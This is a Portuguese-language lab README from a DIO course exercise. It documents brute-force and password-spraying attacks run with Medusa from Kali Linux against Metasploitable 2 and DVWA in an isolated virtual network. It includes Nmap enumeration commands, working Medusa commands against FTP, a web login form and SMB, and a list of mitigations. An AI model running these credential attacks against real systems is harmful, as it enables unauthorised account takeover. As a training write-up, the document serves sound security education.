# Simulacao de Ataques de Forca Bruta com Kali Linux e Medusa

Projeto desenvolvido como parte do desafio pratico da **DIO**, com o objetivo de documentar cenarios de testes de seguranca ofensiva em ambiente controlado, compreendendo ataques de forca bruta e *password spraying*, alem de propor medidas praticas de mitigacao.

> **Aviso Legal:** Todas as tecnicas e comandos documentados aqui tem finalidade exclusivamente educacional e devem ser executados apenas em laboratorios isolados e autorizados.

---

## Objetivos
- Compreender o funcionamento de ataques de forca bruta em diferentes servicos (**FTP**, **Web** e **SMB**).
- Utilizar o **Medusa** no **Kali Linux** para auditoria de senhas em ambiente controlado.
- Reconhecer vulnerabilidades associadas a credenciais fracas e propor medidas de mitigacao.

---

## Arquitetura do Laboratorio
Para garantir isolamento total da rede real, o ambiente e estruturado com duas maquinas virtuais no **VirtualBox**:

| Maquina Virtual | Sistema | Funcao | Rede |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Enumeracao e execucao dos testes (Nmap, Medusa) | Host-Only (Rede Interna) |
| **Alvo** | Metasploitable 2 (com DVWA) | Ambiente intencionalmente vulneravel | Host-Only (Rede Interna) |

### Descoberta do alvo (Enumeracao)
Identificacao da faixa de rede local e varredura de hosts ativos e servicos abertos:

    # Verificar IP da interface do Kali Linux
    ip a

    # Descobrir o IP do Metasploitable 2 na rede Host-Only
    sudo nmap -sn 192.168.56.0/24

    # Enumerar portas e servicos abertos no alvo
    nmap -sV -p 21,80,445 <IP_ALVO>

---

## Wordlists Utilizadas
Para fins didaticos, foram estruturadas duas wordlists enxutas localizadas na pasta `/wordlists`:
- `users.txt`: lista com usuarios comuns de laboratorio.
- `passwords.txt`: lista com senhas fracas/padrao mais recorrentes.

---

## Cenarios de Teste Simulados

### 1. Forca Bruta em FTP (Porta 21)
O protocolo FTP trafega credenciais em texto claro e, sem protecao contra multiplas tentativas, fica vulneravel a ataques automatizados.

    medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4

- `-h`: IP do alvo.
- `-U` / `-P`: caminhos das wordlists de usuarios e senhas.
- `-M ftp`: modulo do servico FTP.
- `-t 4`: numero de threads simultaneas.

### 2. Automacao em Formulario Web (DVWA)
No cenario web utilizando o **DVWA** (*Damn Vulnerable Web Application*), o ataque e direcionado a pagina de login por meio do modulo `web-form`, definindo a mensagem de falha para que o Medusa identifique quando a tentativa e rejeitada.

    medusa -h <IP_ALVO> -u admin -P wordlists/passwords.txt -M web-form \
      -m FORM:"dvwa/login.php" \
      -m DENY-SIGNAL:"Login failed" \
      -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login"

### 3. Password Spraying em SMB (Porta 445)
Diferente da forca bruta tradicional (que testa varias senhas em um unico usuario e costuma bloquear contas), o *password spraying* testa **uma unica senha comum em varios usuarios**.

    medusa -h <IP_ALVO> -U wordlists/users.txt -p msfadmin -M smbnt -t 2

- `-p`: define uma senha unica para ser testada em toda a lista de usuarios.
- `-M smbnt`: modulo de autenticacao SMB/Windows.

---

## Medidas de Mitigacao e Prevencao
A analise dos cenarios reforca a importancia de controles tecnicos para neutralizar esse tipo de ataque:

1. **Politica de senhas fortes e MFA:** exigir senhas longas, complexas e unicas, alem de ativar a autenticacao multifator sempre que possivel.
2. **Bloqueio de contas e Rate Limiting:** limitar tentativas consecutivas de login e aplicar bloqueios temporarios progressivos.
3. **Uso de IDS/IPS e Fail2Ban:** monitorar logs de autenticacao e bloquear automaticamente IPs com comportamento suspeito.
4. **Desativacao de protocolos inseguros:** substituir o FTP tradicional por **SFTP** ou **FTPS** e restringir o acesso ao servico **SMB** apenas a redes internas autorizadas.
5. **Segmentacao de rede e Firewall:** evitar a exposicao direta de servicos administrativos ou de compartilhamento de arquivos a internet.

---

## Referencias
- [Kali Linux — Documentacao Oficial](https://www.kali.org/)
- [Medusa — Parallel Network Login Auditor](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/docs.html)
